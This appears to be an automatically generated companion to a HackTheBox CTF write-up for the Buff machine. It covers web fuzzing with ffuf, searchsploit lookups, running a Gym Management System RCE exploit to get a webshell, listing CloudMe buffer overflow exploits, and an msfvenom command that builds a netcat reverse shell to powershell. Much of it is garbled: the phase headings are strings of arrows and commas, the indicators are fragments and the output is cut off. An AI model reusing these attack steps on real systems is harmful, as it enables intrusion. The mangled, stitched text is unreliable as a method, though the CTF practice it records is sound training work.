# Buff - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-588187CEF70E5EE3`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Buff/buff-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Buff/buff-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Buff - Write-up.

## Concept

Reproduce the documented solution for Buff - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Buff - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- :
- It seems it really exists:
- This CloudMe seems a little bit vulnerable:
- 2020-11-21

## Tools

nmap, ffuf, curl, netcat, python, file, openssl, git

## Phases

### analysis: :

, → → ,

**Expected:** $ ffuf -u http://{target_ip}:8080/FUZZ -c -w
~/CTF/tools/SecLists/Discovery/Web-Content/raft-small-files-lowercase.txt -fc 403
...
/'___\ /'___\
/'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\
\ \_\ \ \____/ \ \_\
\/_/
\/_/
\/___/
\/_/
...
v1.2.0-git
________________________________________________
...
:: Method
: GET
:: URL
: http://{target_ip}:8080/FUZZ
:: Wordlist
: FUZZ:
/home/noraj/CTF/tools/SecLists/Discovery/Web-Content/raft-small-files-lowercase.txt
...
:: Follow redirects : false
:: Calibration
: false
:: Timeout
: 10
:: Threads
: 40
:: Matcher
: Response status: 200,204,301,302,307,401,403
:: Filter
: Response status: 403
________________________________________________
...
home.php
[Status: 200, Size: 143, Words: 18, Lines: 3]
register.php
[Status: 200, Size: 137, Words: 23, Lines: 4]
contact.php
[Status: 200, Size: 4169, Words: 798, Lines: 119]
index.php
[Status: 200, Size: 4969, Words: 935, Lines: 134]
feedback.php
[Status: 200, Size: 4252, Words: 760, Lines: 114]
.
[Status: 200, Size: 4969, Words: 935, Lines: 134]
upload.php
[Status: 200, Size: 107, Words: 12, Lines: 3]
edit.php
[Status: 200, Size: 4282,

### analysis: It seems it really exists:

, → → , → , → ,

```python
$ python2 /usr/share/exploitdb/exploits/php/webapps/48506.py
Traceback (most recent call last):
File "/usr/share/exploitdb/exploits/php/webapps/48506.py", line 38, in 
from colorama import Fore, Back, Style
ImportError: No module named colorama
```

**Expected:** $ searchsploit Gym Management
------------------------------------------------------------------------------------
---------------------------------
...
Exploit Title
| Path
------------------------------------------------------------------------------------
---------------------------------
...
Gym Management System 1.0 - Unauthenticated Remote Code Execution
|
php/webapps/48506.py
...
------------------------------------------------------------------------------------
---------------------------------
...
Shellcodes: No Results
...
$ searchsploit -p 48506
Exploit: Gym Management System 1.0 - Unauthenticated Remote Code Execution
URL: https://www.exploit-db.com/exploits/48506
Path: /usr/share/exploitdb/exploits/php/webapps/48506.py
File Type: Python script, ASCII text executable, with CRLF line terminators
...
$ sudo pacman -S python2-colorama --asdeps
...
$ python2 /usr/share/exploitdb/exploits/php/webapps/48506.py http://{target_ip}:8080/
/\
/vvvvvvvvvvvv \--------------------------------------,
...
ˆˆˆˆˆˆˆˆˆˆˆˆ /============BOKU====================="
\/
...
[+] Successfully connected to webshell.

### analysis: This CloudMe seems a little bit vulnerable:

, → → , → ,

**Expected:** $ searchsploit cloudme
-----------------------------------------------------------------------------------
---------------------------------
...
Exploit Title
| Path
-----------------------------------------------------------------------------------
---------------------------------
...
CloudMe 1.11.2 - Buffer Overflow (PoC)
|
windows/remote/48389.py

### analysis: 2020-11-21

→ , → , , → , → , → , → , → , → , → → ,

**Expected:** CloudMe 1.11.2 - Buffer Overflow (SEH_DEP_ASLR)
|
windows/local/48499.txt
...
Cloudme 1.9 - Buffer Overflow (DEP) (Metasploit)
|
windows_x86-64/remote/45197.rb
...
CloudMe Sync 1.10.9 - Buffer Overflow (SEH)(DEP Bypass)
|
windows_x86-64/local/45159.py
...
CloudMe Sync 1.10.9 - Stack-Based Buffer Overflow (Metasploit)
|
windows/remote/44175.rb
...
CloudMe Sync 1.11.0 - Local Buffer Overflow
|
windows/local/44470.py
...
CloudMe Sync 1.11.2 - Buffer Overflow + Egghunt
|
windows/remote/46218.py
...
CloudMe Sync 1.11.2 Buffer Overflow - WoW64 (DEP Bypass)
|
windows_x86-64/remote/46250.py
...
CloudMe Sync < 1.11.0 - Buffer Overflow
|
windows/remote/44027.py
...
CloudMe Sync < 1.11.0 - Buffer Overflow (SEH) (DEP Bypass)
|
windows_x86-64/remote/44784.py
...
-----------------------------------------------------------------------------------
---------------------------------
...
Shellcodes: No Results
...
$ searchsploit -p 48389
Exploit: CloudMe 1.11.2 - Buffer Overflow (PoC)
URL: https://www.exploit-db.com/exploits/48389
Path: /usr/share/exploitdb/exploits/windows/remote/48389.py
File Type: ASCII text, with CRLF line terminators

### analysis: buf

, →

**Expected:** $ msfvenom -p windows/exec CMD='C:\xampp\htdocs\gym\upload\nc.exe {target_ip} 9999 -e
powershell.exe' -b '\x00\x0A\x0D' -f python -v payload

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Buff/buff-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Buff/buff-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
